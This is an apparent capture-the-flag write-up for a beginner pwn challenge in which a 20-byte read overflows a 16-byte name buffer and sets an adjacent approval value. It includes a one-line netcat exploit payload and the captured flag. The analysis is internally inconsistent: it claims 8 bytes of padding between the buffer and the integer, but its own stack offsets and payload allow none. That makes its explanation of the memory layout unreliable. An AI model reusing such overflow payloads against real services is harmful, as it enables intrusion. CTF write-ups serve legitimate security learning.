# Stack Overflow

**Category:** Pwn  
**Points:** 50  
**Difficulty:** very easy  
**Date solved:** 2026-12-07  
**Connection:** nc chals.tropicalhunters.com 9002  

## Challenge statement

A request asks for a name and stores an approval flag right next to it. The name is just text, or so it seems. Connect over netcat and get the request approved.

## Status

Solved. Full technical write-up below.

## Analysis

`main` reserves 16 bytes for the "name" (`rbp-0x20`) and, after 8 bytes of padding, a
4-byte "approval" integer (`rbp-0x10`). The program reads 20 bytes with `read()` without
validating the buffer size, so the last 4 bytes land on the approval integer, which is
compared against `0x44434241` (little-endian for 'A' 'B' 'C' 'D').

## Exploitation

```bash
python3 -c "import sys; sys.stdout.buffer.write(b'A'*16 + b'ABCD')" | nc chals.tropicalhunters.com 9002
```

## Flag

```
TH{FDSm1af2921WSINb1a3EwFQE}
```
